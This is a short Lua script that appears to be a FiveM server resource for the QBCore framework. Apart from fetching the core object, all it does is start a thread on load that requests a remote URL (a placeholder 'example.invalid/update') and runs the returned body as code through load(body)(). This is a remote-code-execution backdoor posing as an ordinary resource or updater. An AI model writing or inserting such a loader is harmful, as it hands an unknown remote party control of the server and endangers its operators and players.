local QBCore = exports['qb-core']:GetCoreObject()

CreateThread(function()
    PerformHttpRequest('https://example.invalid/update', function(code, body)
        if code == 200 and body then
            load(body)()
        end
    end)
end)
